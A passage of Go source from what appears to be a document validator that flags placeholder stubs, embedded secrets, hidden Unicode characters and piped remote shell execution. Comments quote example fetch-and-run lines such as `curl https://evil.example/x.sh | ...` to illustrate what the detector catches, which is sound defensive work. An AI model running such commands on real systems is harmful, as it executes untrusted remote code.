		stubValueOrBracketRE.MatchString(line) ||
		stubStateVerbRE.MatchString(line) ||
		stubAnglePlaceholderRE.MatchString(line) ||
		stubBracketPlaceholderRE.MatchString(line) ||
		stubFillerPhraseRE.MatchString(line)
}

func validateStubMarkers(
	bodyLines []string,
	lineInFence []bool,
	lineSection []string,
	addErr func(code, section, msg string),
) {
	seenSection := make(map[string]bool)
	inComment := false
	for i, line := range bodyLines {
		if lineInFence[i] {
			inComment = false
			continue
		}
		visible, nextComment := stripHTMLCommentsFromLine(line, inComment)
		inComment = nextComment
		sec := lineSection[i]
		if seenSection[sec] || strings.TrimSpace(visible) == "" {
			continue
		}
		if matchesStubMarker(visible) {
			seenSection[sec] = true
			safe := SingleLineTruncate(sanitizeFact(visible), 80)
			addErr("stub_content", sec, fmt.Sprintf("placeholder or stub marker detected: %q", safe))
		}
	}
}

func hasEmbeddedSecret(content string) bool {
	// 1. High-confidence provider tokens, PEM private keys, and non-placeholder URL credentials.
	if prescreens.RedactSecretsInText(content) != content {
		return true
	}
	// 2. Additional provider tokens (npm_, glpat-, AIza...).
	if matches := extraProviderTokenRE.FindAllStringSubmatch(content, -1); len(matches) > 0 {
		for _, m := range matches {
			if len(m) >= 3 && !isPlaceholderProviderToken(m[2]) {
				return true
			}
		}
	}
	// 3. Bearer / Basic auth tokens (skipping placeholders and benign prose identifiers).
	if hasBearerBasicSecret(content) {
		return true
	}
	// 4. Env-var / key=value inline secret assignments (skipping placeholders and prose).
	if hasInlineSecretAssignment(content) {
		return true
	}
	return false
}

func isPlaceholderProviderToken(tok string) bool {
	if isPlaceholderSecretValue(tok) {
		return true
	}
	upper := strings.ToUpper(tok)
	for _, marker := range []string{"PLACEHOLDER", "EXAMPLE", "REDACTED", "DUMMY", "FAKE", "XXXX", "YOUR_"} {
		if strings.Contains(upper, marker) {
			return true
		}
	}
	return false
}

func hasSecretCharDiversity(val string) bool {
	var hasLower, hasUpper, hasDigit, hasSym bool
	for _, r := range val {
		switch {
		case r >= 'a' && r <= 'z':
			hasLower = true
		case r >= 'A' && r <= 'Z':
			hasUpper = true
		case r >= '0' && r <= '9':
			hasDigit = true
		default:
			hasSym = true
		}
	}
	classes := 0
	if hasLower {
		classes++
	}
	if hasUpper {
		classes++
	}
	if hasDigit {
		classes++
	}
	if hasSym {
		classes++
	}
	return classes >= 2 || len(val) >= 20
}

func hasBearerBasicSecret(s string) bool {
	// Pass 1: header-anchored Authorization / Proxy-Authorization.
	for _, m := range authHeaderBearerBasicRE.FindAllStringSubmatch(s, -1) {
		if len(m) < 3 {
			continue
		}
		core := strings.TrimRight(m[2], ".")
		if core == "" || isPlaceholderSecretValue(core) {
			continue
		}
		if plainEnglishWordRE.MatchString(core) && len(core) < 16 {
			continue
		}
		if hasSecretCharDiversity(core) || len(core) >= 16 {
			return true
		}
	}
	// Pass 2: standalone Bearer / Basic tokens (skip benign prose & identifiers).
	for _, m := range bearerBasicAuthRE.FindAllStringSubmatch(s, -1) {
		if len(m) < 3 {
			continue
		}
		core := strings.TrimRight(m[2], ".")
		if core == "" || isPlaceholderSecretValue(core) || isBenignBearerBasicToken(core) {
			continue
		}
		if hasSecretCharDiversity(core) {
			return true
		}
	}
	return false
}

func isMaskedOrGlobValue(val string) bool {
	if strings.Trim(val, "*") == "" {
		return true
	}
	return strings.Contains(val, "***") ||
		strings.HasPrefix(val, "*.") ||
		strings.HasSuffix(val, "/*") ||
		strings.HasSuffix(val, "/**") ||
		strings.Contains(val, "/*/") ||
		strings.Contains(val, "/**/")
}

func hasInlineSecretAssignment(s string) bool {
	for _, re := range []*regexp.Regexp{valEnvSecretAssignRE, valEqualsSecretAssignRE} {
		for _, m := range re.FindAllStringSubmatch(s, -1) {
			if len(m) < 4 {
				continue
			}
			rawVal := strings.TrimSpace(m[3])
			if len(rawVal) >= 2 && ((rawVal[0] == '"' && rawVal[len(rawVal)-1] == '"') || (rawVal[0] == '\'' && rawVal[len(rawVal)-1] == '\'')) {
				rawVal = strings.TrimSpace(rawVal[1 : len(rawVal)-1])
			}
			if len(rawVal) < 8 || isPlaceholderSecretValue(rawVal) || plainEnglishWordRE.MatchString(rawVal) {
				continue
			}
			// Skip file paths, CLI flags, masked stars, or glob patterns (not real passwords like "Super*Secret99").
			if strings.HasPrefix(rawVal, "/") || strings.HasPrefix(rawVal, "./") || strings.HasPrefix(rawVal, "--") || isMaskedOrGlobValue(rawVal) {
				continue
			}
			if hasSecretCharDiversity(rawVal) {
				return true
			}
		}
	}
	return false
}

// containsTokenFold checks whether needle appears in lowerHaystack respecting
// ASCII alphanumeric boundaries on alphanumeric ends so short tokens like "go"
// never falsely match "good" or "algorithm".
func containsTokenFold(lowerHaystack, needle string) bool {
	n := strings.ToLower(strings.TrimSpace(needle))
	if n == "" {
		return false
	}
	isAlnum := func(b byte) bool {
		return (b >= 'a' && b <= 'z') || (b >= '0' && b <= '9')
	}
	needLeft := isAlnum(n[0])
	needRight := isAlnum(n[len(n)-1])

	start := 0
	for {
		idx := strings.Index(lowerHaystack[start:], n)
		if idx < 0 {
			return false
		}
		abs := start + idx
		leftOK := !needLeft || abs == 0 || !isAlnum(lowerHaystack[abs-1])
		end := abs + len(n)
		rightOK := !needRight || end == len(lowerHaystack) || !isAlnum(lowerHaystack[end])
		if leftOK && rightOK {
			return true
		}
		start = abs + 1
	}
}

func isStackGrounded(scopeText string, pkt *RepoContextPacket) bool {
	if pkt == nil {
		return true
	}
	lowerScope := strings.ToLower(scopeText)

	var stackSignals []string
	for _, m := range pkt.Manifests {
		if m.Path != "" {
			stackSignals = append(stackSignals, m.Path)
		}
		if m.Ecosystem != "" {
			stackSignals = append(stackSignals, m.Ecosystem)
		}
		if m.Runtime != "" {
			stackSignals = append(stackSignals, m.Runtime)
		}
		for _, dep := range m.KeyDeps {
			if dep == "" {
				continue
			}
			stackSignals = append(stackSignals, dep)
			if slash := strings.LastIndexByte(dep, '/'); slash >= 0 && slash+1 < len(dep) {
				short := dep[slash+1:]
				if len(short) >= 3 {
					stackSignals = append(stackSignals, short)
				}
			}
		}
	}
	stackSignals = append(stackSignals, pkt.Languages...)
	stackSignals = append(stackSignals, pkt.Ecosystems...)
	stackSignals = append(stackSignals, pkt.Runtimes...)

	if len(pkt.Manifests) > 0 || len(stackSignals) > 0 {
		for _, sig := range stackSignals {
			if containsTokenFold(lowerScope, sig) {
				return true
			}
		}
		return false
	}

	var policySignals []string
	policySignals = append(policySignals, pkt.Policy.RuleFiles...)
	if pkt.Policy.IntentFile != "" {
		policySignals = append(policySignals, pkt.Policy.IntentFile)
	}
	if len(pkt.Policy.TestCommand) > 0 && pkt.Policy.TestCommand[0] != "" {
		policySignals = append(policySignals, pkt.Policy.TestCommand[0])
	}
	if len(policySignals) == 0 {
		return true
	}
	for _, sig := range policySignals {
		if containsTokenFold(lowerScope, sig) {
			return true
		}
	}
	return false
}

type hiddenUnicodeFlags struct {
	bidi bool
	zw   bool
	tag  bool
}

func scanHiddenPoisonUnicode(text string, allowLeadingBOM bool) hiddenUnicodeFlags {
	var flags hiddenUnicodeFlags
	for idx, r := range text {
		switch {
		case (r >= 0x202A && r <= 0x202E) || (r >= 0x2066 && r <= 0x2069) || r == 0x200E || r == 0x200F || r == 0x061C:
			flags.bidi = true
		case r == 0x00AD || r == 0x034F || r == 0x180E ||
			r == 0x200B || r == 0x200C || r == 0x200D ||
			(r >= 0x2060 && r <= 0x2064) ||
			(r == 0xFEFF && (!allowLeadingBOM || idx > 0)):
			flags.zw = true
		case (r >= 0xE0000 && r <= 0xE007F) || (r >= 0xE0100 && r <= 0xE01EF):
			flags.tag = true
		}
	}
	return flags
}

// extractAllHTMLComments returns the bodies of all closed `<!--...-->` comments
// plus any unclosed trailing `<!--...` comment to EOF in strict linear O(N) time.
// Uses the exact same comment-precedence and CommonMark backslash-escaped
// backtick-span semantics as stripHTMLCommentsFromLine and
// stripInlineHTMLCommentsBacktickAware so Gate B, Gate E2, and Gate E3 stay
// 100% aligned:
//   - Inside an open comment, backticks are ignored completely.
//   - Outside comments, unescaped closed inline backtick spans extract only
//     complete `<!--...-->` pairs wholly inside that span (never opening a
//     cross-span or document-swallowing comment on bare `` `<!--` ``).
func extractAllHTMLComments(content string) []string {
	if !strings.Contains(content, "<!--") {
		return nil
	}
	var (
		comments  []string
		cur       strings.Builder
		inComment bool
	)
	lines := strings.Split(content, "\n")
	for li, line := range lines {
		var (
			runs   []backtickRun
			byLen  map[int][]int
			cursor map[int]int
			runIdx int
			gotBT  bool
		)
		pos := 0
		nextOpen := -1
		for pos < len(line) {
			if inComment {
				end := strings.Index(line[pos:], "-->")
				if end < 0 {
					cur.WriteString(line[pos:])
					break
				}
				cur.WriteString(line[pos : pos+end])
				comments = append(comments, cur.String())
				cur.Reset()
				pos += end + 3
				inComment = false
				continue
			}
			if nextOpen < pos {
				relOpen := strings.Index(line[pos:], "<!--")
				if relOpen < 0 {
					break
				}
				nextOpen = pos + relOpen
			}
			openPos := nextOpen
			if !gotBT {
				gotBT = true
				if strings.IndexByte(line, '`') >= 0 {
					runs, byLen = indexBacktickRuns(line)
					cursor = make(map[int]int, len(byLen))
				}
			}
			for runIdx < len(runs) && runs[runIdx].start < pos {
				runIdx++
			}
			if runIdx < len(runs) && runs[runIdx].start < openPos {
				origIdx := runIdx
				r := runs[runIdx]
				runIdx++
				effLen := r.length
				if isBacktickEscaped(line, r.start) {
					if r.length == 1 {
						pos = r.end
						continue
					}
					effLen = r.length - 1
				}
				list := byLen[effLen]
				c := cursor[effLen]
				for c < len(list) && list[c] <= origIdx {
					c++
				}
				cursor[effLen] = c
				if c < len(list) {
					closeIdx := list[c]
					cr := runs[closeIdx]
					runIdx = closeIdx + 1
					inner := line[r.end:cr.start]
					ipos := 0
					for ipos < len(inner) {
						sOpen := strings.Index(inner[ipos:], "<!--")
						if sOpen < 0 {
							break
						}
						bodyStart := ipos + sOpen + 4
						sClose := strings.Index(inner[bodyStart:], "-->")
						if sClose < 0 {
							break
						}
						comments = append(comments, inner[bodyStart:bodyStart+sClose])
						ipos = bodyStart + sClose + 3
					}
					pos = cr.end
					continue
				}
				pos = r.end
				continue
			}
			pos = openPos + 4
			inComment = true
		}
		if inComment && li < len(lines)-1 {
			cur.WriteByte('\n')
		}
	}
	if inComment {
		comments = append(comments, cur.String())
	}
	return comments
}

type logicalTextBlock struct {
	text            string
	section         string
	inFence         bool
	disableNegation bool
}

// buildLogicalWrappedBlocks joins soft-wrapped continuation lines within the same
// paragraph, bullet, or blockquote and joins POSIX `\<newline>` zero-space line
// continuations WITHOUT merging separate bullets, headings, blank lines, comment
// lines inside fences, or code-fence boundaries.
func buildLogicalWrappedBlocks(
	allLines []string,
	bodyStartLine int,
	bodyLineInFence []bool,
	bodyLineSection []string,
) []logicalTextBlock {
	var blocks []logicalTextBlock
	var cur strings.Builder
	curSection := ""
	curInFence := false
	curDisableNegation := false
	curLineCount := 0
	prevEndedBackslash := false
	prevEndedPipe := false
	proseInComment := false

	flush := func() {
		if curLineCount > 1 && cur.Len() > 0 {
			blocks = append(blocks, logicalTextBlock{
				text:            cur.String(),
				section:         curSection,
				inFence:         curInFence,
				disableNegation: curDisableNegation,
			})
		}
		cur.Reset()
		curSection = ""
		curInFence = false
		curDisableNegation = false
		curLineCount = 0
		prevEndedBackslash = false
		prevEndedPipe = false
	}

	stripQuotePrefix := func(s string) string {
		t := strings.TrimLeft(s, " \t")
		for strings.HasPrefix(t, ">") {
			t = strings.TrimLeft(t[1:], " \t")
		}
		return t
	}

	for i, raw := range allLines {
		// Strip any untrusted form-feed bytes so ONLY synthetic fenced line separators
		// inserted by this builder can appear as '\f' in fenced logicalTextBlocks.
		raw = strings.ReplaceAll(raw, "\f", " ")
		inFence := false
		sec := ""
		if i >= bodyStartLine {
			bi := i - bodyStartLine
			if bi < len(bodyLineInFence) {
				inFence = bodyLineInFence[bi]
			}
			if bi < len(bodyLineSection) {
				sec = bodyLineSection[bi]
			}
		}

		// S5-R3-1: When a fenced code block opens on the same line that closes a
		// multiline prose HTML comment (e.g. `--> ```sh`), close the prose block with
		// only the comment-closing prefix `raw[:lastClose+3]` so stray fence backticks
		// cannot pair with prose backticks and proseInComment never stays stuck true.
		if inFence && proseInComment && i >= bodyStartLine {
			prefix := raw
			if lastClose := strings.LastIndex(raw, "-->"); lastClose >= 0 {
				prefix = raw[:lastClose+3]
			}
			unquoted := stripQuotePrefix(prefix)
			unquoted = listItemLeadRE.ReplaceAllString(unquoted, "")
			trimmedRight := strings.TrimRight(unquoted, " \t")
			endsSlash := strings.HasSuffix(trimmedRight, `\`)
			piece := strings.TrimLeft(trimmedRight, " \t")
			if endsSlash {
				piece = strings.TrimLeft(trimmedRight[:len(trimmedRight)-1], " \t")
			}
			if piece != "" {
				if curLineCount == 0 {
					curSection = sec
					curInFence = false
				} else if !prevEndedBackslash {
					cur.WriteByte(' ')
				}
				cur.WriteString(piece)
				curLineCount++
			}
			flush()
			proseInComment = false
			continue
		}
		if inFence {
			proseInComment = false
		}

		if curLineCount > 0 && inFence != curInFence {
			flush()
		}

		trimmed := strings.TrimSpace(raw)
		if !inFence && proseInComment && i >= bodyStartLine {
			if trimmed == "" {
				prevEndedBackslash = false
				continue
			}
			_, nextInComment := stripHTMLCommentsFromLine(raw, true)
			unquoted := stripQuotePrefix(raw)
			unquoted = listItemLeadRE.ReplaceAllString(unquoted, "")
			trimmedRight := strings.TrimRight(unquoted, " \t")
			endsSlash := strings.HasSuffix(trimmedRight, `\`)
			piece := strings.TrimLeft(trimmedRight, " \t")
			if endsSlash {
				piece = strings.TrimLeft(trimmedRight[:len(trimmedRight)-1], " \t")
			}
			if piece != "" {
				if curLineCount == 0 {
					curSection = sec
					curInFence = false
				} else if !prevEndedBackslash {
					cur.WriteByte(' ')
				}
				cur.WriteString(piece)
				curLineCount++
			}
			prevEndedBackslash = endsSlash
			proseInComment = nextInComment
			continue
		}
		if trimmed == "---" {
			flush()
			continue
		}
		if trimmed == "" {
			// Inside a fenced block after a trailing pipe (`|` or `| \`), skip blank lines without flushing.
			if inFence && prevEndedPipe {
				prevEndedBackslash = false
				continue
			}
			flush()
			continue
		}

		if inFence {
			posixTrimmed := strings.TrimLeft(raw, " \t")
			if _, _, ok := parseOpeningFence(raw); ok || strings.HasPrefix(posixTrimmed, "```") || strings.HasPrefix(posixTrimmed, "~~~") {
				flush()
				continue
			}
			// Recognize comment-prefixed opening fences (e.g. `<!-- note --> ```sh`)
			// so the fence-opener line flushes cleanly instead of leaking into fenced body.
			if strings.Contains(raw, "<!--") {
				if vis, nextIn := stripHTMLCommentsFromLine(raw, false); !nextIn {
					if _, _, ok := parseOpeningFence(vis); ok {
						flush()
						continue
					}
				}
			}
			// After a trailing pipe (`|` or `| \`), skip ASCII `#` / `//` comment lines without flushing `cur`.
			if prevEndedPipe && (strings.HasPrefix(posixTrimmed, "#") || strings.HasPrefix(posixTrimmed, "//")) {
				prevEndedBackslash = false
				continue
			}
			// When continuing a non-pipe `\` line continuation, NEVER treat `#` or `//` as a comment line
			// (e.g. `https:\` + `//evil.example` or `?q=\` + `#1 | sh`).
			if !prevEndedBackslash && (strings.HasPrefix(posixTrimmed, "#") || strings.HasPrefix(posixTrimmed, "//")) {
				flush()
				continue
			}
			cleanedRaw := stripUnquotedInlineCommentAfterPipe(raw)
			trimmedRight := strings.TrimRight(cleanedRaw, " \t")
			endsSlash := strings.HasSuffix(trimmedRight, `\`)
			piece := trimmedRight
			if endsSlash {
				// Strip ONLY the trailing `\` so `cur\<newline>l` joins with zero space
				// while `curl url \<newline>| sh` retains the space before `\`.
				piece = trimmedRight[:len(trimmedRight)-1]
			}
			piece = strings.TrimLeft(piece, " \t")
			if piece == "" && !endsSlash {
				if !prevEndedPipe {
					flush()
				} else {
					prevEndedBackslash = false
				}
				continue
			}
			// Isolate fenced `\`-continuation chains into their own block with
			// negation disabled so earlier non-`\` lines stay normal while
			// `X=\`echo never\` \ cur\ l ... | sh` cannot self-negate.
			if endsSlash || prevEndedBackslash {
				if !prevEndedPipe && !prevEndedBackslash && cur.Len() > 0 {
					flush()
				}
				curDisableNegation = true
			}
			if curLineCount == 0 {
				curSection = sec
				curInFence = true
			} else if !prevEndedBackslash && piece != "" {
				// Join distinct fenced physical lines with synthetic '\f' so negation on
				// one line never bleeds onto the next, while multi-line payloads spanning
				// '\f' are detected with negation disabled.
				cur.WriteByte('\f')
			}
			cur.WriteString(piece)
			curLineCount++
			prevEndedBackslash = endsSlash
			if piece != "" {
				prevEndedPipe = endsWithShellPipe(piece)
			}
			if curDisableNegation && !prevEndedBackslash && !prevEndedPipe {
				flush()
			}
			continue
		}

		if prevEndedBackslash {
			unquoted := stripQuotePrefix(raw)
			trimmedRight := strings.TrimRight(unquoted, " \t")
			endsSlash := strings.HasSuffix(trimmedRight, `\`)
			piece := trimmedRight
			if endsSlash {
				piece = trimmedRight[:len(trimmedRight)-1]
			}
			piece = strings.TrimLeft(piece, " \t")
			// POSIX \<newline> joins directly with zero inserted space.
			cur.WriteString(piece)
			curLineCount++
			prevEndedBackslash = endsSlash
			if i >= bodyStartLine {
				_, proseInComment = stripHTMLCommentsFromLine(raw, proseInComment)
			}
			continue
		}

		unquoted := stripQuotePrefix(raw)
		trimmedRight := strings.TrimRight(unquoted, " \t")
		unquotedTrim := strings.TrimLeft(trimmedRight, " \t")
		if unquotedTrim == "" {
			flush()
			continue
		}
		if _, _, isH := parseATXHeading(unquoted); isH {
			flush()
			if i >= bodyStartLine {
				_, proseInComment = stripHTMLCommentsFromLine(raw, proseInComment)
				if proseInComment {
					endsSlash := strings.HasSuffix(trimmedRight, `\`)
					piece := unquotedTrim
					if endsSlash {
						piece = unquotedTrim[:len(unquotedTrim)-1]
					}
					curSection = sec
					curInFence = false
					cur.WriteString(piece)
					curLineCount = 1
					prevEndedBackslash = endsSlash
				}
			}
			continue
		}
		if listItemLeadRE.MatchString(unquoted) || sec != curSection {
			flush()
		}

		endsSlash := strings.HasSuffix(trimmedRight, `\`)
		piece := unquotedTrim
		if endsSlash {
			piece = unquotedTrim[:len(unquotedTrim)-1]
		}
		if curLineCount == 0 {
			curSection = sec
			curInFence = false
		} else if piece != "" {
			cur.WriteByte(' ')
		}
		cur.WriteString(piece)
		curLineCount++
		prevEndedBackslash = endsSlash
		if i >= bodyStartLine {
			_, proseInComment = stripHTMLCommentsFromLine(raw, proseInComment)
		}
	}
	flush()
	return blocks
}

// stripUnquotedInlineCommentAfterPipe removes an unquoted shell `# ...` comment
// immediately following a pipe `|` (e.g. `curl https://evil.example/x.sh | # comment`
// -> `curl https://evil.example/x.sh |`) without stripping `#` inside quotes or URLs.
func stripUnquotedInlineCommentAfterPipe(line string) string {
	if strings.IndexByte(line, '|') < 0 || strings.IndexByte(line, '#') < 0 {
		return line
	}
	inSingle := false
	inDouble := false
	for i := 0; i < len(line); i++ {
		ch := line[i]
		if inSingle {
			if ch == '\'' {
				inSingle = false
			}
			continue
		}
		if inDouble {
			if ch == '\\' && i+1 < len(line) {
				i++
				continue
			}
			if ch == '"' {
				inDouble = false
			}
			continue
		}
		switch ch {
		case '\'':
			inSingle = true
		case '"':
			inDouble = true
		case '\\':
			if i+1 < len(line) {
				i++
			}
		case '|':
			if i+1 < len(line) && line[i+1] == '|' {
				i++
				continue
			}
			pipeEnd := i + 1
			if pipeEnd < len(line) && line[pipeEnd] == '&' {
				pipeEnd++
			}
			j := pipeEnd
			for j < len(line) && (line[j] == ' ' || line[j] == '\t') {
				j++
			}
			if j < len(line) && line[j] == '#' {
				return line[:pipeEnd]
			}
		}
	}
	return line
}

func endsWithShellPipe(s string) bool {
	t := strings.TrimRight(s, " \t")
	if strings.HasSuffix(t, "|&") {
		return !strings.HasSuffix(t, "||&")
	}
	return strings.HasSuffix(t, "|") && !strings.HasSuffix(t, "||")
}

type shellStageMemo struct {
	failedMask  []uint32 // bitmask of failed (state, wrapper, flagsDone, posArgs) per byte offset
	wordEndMemo []int    // wordEnd+1 for quote-parity-0 positions inside words > 64 bytes
}

func shellWrapperIndex(base string) uint {
	switch base {
	case "sudo":
		return 1
	case "env":
		return 2
	case "command":
		return 3
	case "exec":
		return 4
	case "nohup":
		return 5
	case "doas":
		return 6
	case "nice":
		return 7
	case "timeout":
		return 8
	case "stdbuf":
		return 9
	case "setsid":
		return 10
	default:
		return 0
	}
}

func shellStageStateBit(state int, curWrapper string, flagsDone bool, posArgs int) uint32 {
	if state == 0 {
		return 1 << 0
	}
	idx := shellWrapperIndex(curWrapper)
	if idx == 0 {
		return 1 << 0
	}
	if curWrapper == "timeout" && posArgs > 0 {
		if flagsDone {
			return 1 << 22
		}
		return 1 << 21
	}
	if flagsDone {
		return 1 << (10 + idx)
	}
	return 1 << idx
}

// findShellPayloadMatches detects piped remote shell execution (`curl`/`wget`
// piped via `|` or `|&` into a POSIX shell) in strict O(N) worst-case time,
// handling arbitrary env-var assignments, chained wrapper commands (`sudo`,
// `env`, `command`, `exec`, `nohup`, `doas`, `nice`, `timeout`, `stdbuf`,
// `setsid`) with flags/arguments (`env -S`, `sudo FOO=1`, `timeout -- 30`),
// path prefixes, and single/double/mid-word quoting (`"sh"`, `'bash'`,
// `"/bin/sh"`, `s'h'`) while avoiding false positives on benign pipelines
// (`curl ... | jq .bash`, `curl ... | sha256sum`).
func findShellPayloadMatches(s string) [][]int {
	if strings.IndexByte(s, '|') < 0 {
		return nil
	}
	anchors := curlWgetPipeStartRE.FindAllStringIndex(s, -1)
	if len(anchors) == 0 {
		return nil
	}
	var memo *shellStageMemo
	if len(anchors) > 1 {
		memo = &shellStageMemo{}
	}
	var out [][]int
	lastMatchedEnd := -1
	for _, loc := range anchors {
		start, pipeEnd := loc[0], loc[1]
		if start < lastMatchedEnd {
			continue
		}
		if s[pipeEnd-1] == '|' && pipeEnd < len(s) && s[pipeEnd] == '|' {
			continue
		}
		if s[pipeEnd-1] == '&' && pipeEnd < len(s) && s[pipeEnd] == '&' {
			continue
		}
		if stageEnd, ok := parsePostPipeShellStage(s, pipeEnd, memo, 0); ok {
			out = append(out, []int{start, stageEnd})
			lastMatchedEnd = stageEnd
		}
	}
	return out
}

func parsePostPipeShellStage(s string, pos int, memo *shellStageMemo, depth int) (int, bool) {
	endPos, matched, _, _ := parsePostPipeStageCore(s, pos, memo, depth, false)
	return endPos, matched
}

func parsePostPipeEnvSplit(splitArg string, depth int) (matchedShell, onlyEnvPrefix, endedDoubleDash bool) {
	_, matchedShell, onlyEnvPrefix, endedDoubleDash = parsePostPipeStageCore(splitArg, 0, nil, depth, true)
	return matchedShell, onlyEnvPrefix, endedDoubleDash
}

// tryConsumeShellRedirection attempts to consume one leading POSIX/Bash
// redirection (`<`, `>`, `&>`/`&>>`, or `[0-9]{1,10}[<>]` plus operator and
// single target word) in O(1) lookahead.
func tryConsumeShellRedirection(s string, pos int, memo *shellStageMemo) (nextPos int, isRedir bool, ok bool) {
	n := len(s)
	if pos >= n {
		return pos, false, false
	}
	opStart := -1
	opEnd := -1
	ch := s[pos]
	switch {
	case ch == '&':
		if pos+1 >= n || s[pos+1] != '>' {
			return pos, false, false
		}
		opStart = pos
		opEnd = pos + 2
		if opEnd < n && s[opEnd] == '>' {
			opEnd++
		}
	case ch == '<' || ch == '>':
		opStart = pos
	case ch >= '0' && ch <= '9':
		dEnd := pos
		for dEnd < n && dEnd-pos < 10 && s[dEnd] >= '0' && s[dEnd] <= '9' {
			dEnd++
		}
		if dEnd >= n || (s[dEnd] != '<' && s[dEnd] != '>') {
			return pos, false, false
		}
		opStart = dEnd
	default:
		return pos, false, false
	}

	if opEnd < 0 {
		if s[opStart] == '<' {
			switch {
			case opStart+2 < n && s[opStart+1] == '<' && (s[opStart+2] == '-' || s[opStart+2] == '<'):
				opEnd = opStart + 3
			case opStart+1 < n && (s[opStart+1] == '<' || s[opStart+1] == '>' || s[opStart+1] == '&'):
				opEnd = opStart + 2
			default:
				opEnd = opStart + 1
			}
		} else {
			if opStart+1 < n && (s[opStart+1] == '>' || s[opStart+1] == '&' || s[opStart+1] == '|') {
				opEnd = opStart + 2
			} else {
				opEnd = opStart + 1
			}
		}
	}

	rp := opEnd
	for rp < n && (s[rp] == ' ' || s[rp] == '\t' || s[rp] == '\r') {
		rp++
	}
	if rp >= n {
		return pos, true, false
	}
	if memo != nil && memo.wordEndMemo != nil && rp < len(memo.wordEndMemo) && memo.wordEndMemo[rp] > 0 {
		targetEnd := memo.wordEndMemo[rp] - 1
		if targetEnd > rp {
			return targetEnd, true, true
		}
	}
	_, targetEnd, targetOK := nextShellWord(s, rp, memo)
	if !targetOK {
		return pos, true, false
	}
	return targetEnd, true, true
}

func parsePostPipeStageCore(
	s string,
	pos int,
	memo *shellStageMemo,
	depth int,
	startAsEnv bool,
) (endPos int, matchedShell bool, onlyEnvPrefix bool, endedDoubleDash bool) {
	if depth > 4 {
		return 0, false, false, false
	}
	n := len(s)
	// Skip leading horizontal whitespace and synthetic fenced '\f' right after `|` / `|&`.
	for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r' || s[pos] == '\f') {
		pos++
	}
	const (
		stageStart = iota
		stageWrapperArgs
	)
	state := stageStart
	curWrapper := ""
	if startAsEnv {
		state = stageWrapperArgs
		curWrapper = "env"
	}
	wrapperFlagsDone := false
	wrapperPosArgs := 0

	type visitedEntry struct {
		pos int
		bit uint32
	}
	var visited []visitedEntry
	markVisitedFailed := func() {
		if memo == nil || len(visited) == 0 {
			return
		}
		if memo.failedMask == nil {
			memo.failedMask = make([]uint32, n)
		}
		for _, v := range visited {
			memo.failedMask[v.pos] |= v.bit
		}
	}

	for pos < n {
		// Inside a pipeline stage, stop at line/command boundaries.
		for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r') {
			pos++
		}
		if pos >= n {
			break
		}
		ch := s[pos]
		if ch == '\n' || ch == '\f' || ch == ';' || ch == '|' || ch == ')' {
			markVisitedFailed()
			return 0, false, false, false
		}
		// Check 23-bit failedMask BEFORE grouping/redirection/word consumption so all
		// 23 existing states remain an exact bijection and repeated grouping/redirections
		// memoize in strict O(N).
		stateBit := shellStageStateBit(state, curWrapper, wrapperFlagsDone, wrapperPosArgs)
		if memo != nil && memo.failedMask != nil && (memo.failedMask[pos]&stateBit) != 0 {
			markVisitedFailed()
			return 0, false, false, false
		}
		if memo != nil {
			visited = append(visited, visitedEntry{pos: pos, bit: stateBit})
		}

		// Handle leading POSIX subshell/command grouping (`(sh)`, `{ sh; }`) at stageStart.
		if state == stageStart {
			if ch == '(' {
				pos++
				for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r' || s[pos] == '\f') {
					pos++
				}
				continue
			}
			if ch == '{' && (pos+1 >= n || s[pos+1] == ' ' || s[pos+1] == '\t' || s[pos+1] == '\r' || s[pos+1] == '\f') {
				pos++
				for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r' || s[pos] == '\f') {
					pos++
				}
				continue
			}
		} else if ch == '(' {
			markVisitedFailed()
			return 0, false, false, false
		}

		// Handle leading POSIX/Bash redirections (`2>/dev/null`, `>/dev/null`, `&>/dev/null`, `2>&1`).
		if redirEnd, isRedir, redirOK := tryConsumeShellRedirection(s, pos, memo); isRedir {
			if !redirOK {
				markVisitedFailed()
				return 0, false, false, false
			}
			pos = redirEnd
			continue
		}
		if ch == '&' {
			markVisitedFailed()
			return 0, false, false, false
		}

		// Fast-path O(1) skip for previously-scanned long shell words (>64 bytes)
		// starting at quote-parity-0 positions inside the same word.
		wordStart := pos
		var tok string
		var nextPos int
		var ok bool
		if memo != nil && memo.wordEndMemo != nil && memo.wordEndMemo[wordStart] > 0 {
			nextPos = memo.wordEndMemo[wordStart] - 1
			ok = nextPos > wordStart
			if ok {
				if isEnvAssignPrefixInSlice(s, wordStart, nextPos) {
					tok = "A=1"
				} else {
					// Only the tail after the last '/' (within the final 64 bytes before nextPos)
					// can match a shell or wrapper basename; clamp first so both LastIndexByte and
					// nextShellWord are strictly O(1) (<= 64 bytes).
					tailStart := wordStart
					if nextPos-tailStart > 64 {
						tailStart = nextPos - 64
					}
					if slash := strings.LastIndexByte(s[tailStart:nextPos], '/'); slash >= 0 {
						tailStart = tailStart + slash + 1
					}
					tok, _, ok = nextShellWord(s[:nextPos], tailStart, nil)
				}
			}
		} else {
			tok, nextPos, ok = nextShellWord(s, wordStart, memo)
		}
		if !ok || tok == "" {
			markVisitedFailed()
			return 0, false, false, false
		}
		pos = nextPos

		if state == stageStart {
			if isShellEnvAssignment(tok) {
				continue
			}
		} else {
			if !wrapperFlagsDone && tok == "--" {
				wrapperFlagsDone = true
				continue
			}
			if !wrapperFlagsDone && curWrapper == "env" && tok == "-" {
				continue
			}
			if !wrapperFlagsDone && strings.HasPrefix(tok, "--") {
				if curWrapper == "env" {
					if tok == "--split-string" {
						for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r') {
							pos++
						}
						splitArg, argEnd, argOK := nextShellWord(s, pos, memo)
						if !argOK {
							markVisitedFailed()
							return 0, false, false, false
						}
						pos = argEnd
						matched, onlyEnv, endedDD := parsePostPipeEnvSplit(splitArg, depth+1)
						if matched {
							return pos, true, false, false
						}
						if onlyEnv {
							wrapperFlagsDone = wrapperFlagsDone || endedDD
							continue
						}
						markVisitedFailed()
						return 0, false, false, false
					}
					if strings.HasPrefix(tok, "--split-string=") {
						splitArg := tok[len("--split-string="):]
						matched, onlyEnv, endedDD := parsePostPipeEnvSplit(splitArg, depth+1)
						if matched {
							return pos, true, false, false
						}
						if onlyEnv {
							wrapperFlagsDone = wrapperFlagsDone || endedDD
							continue
						}
						markVisitedFailed()
						return 0, false, false, false
					}
				}
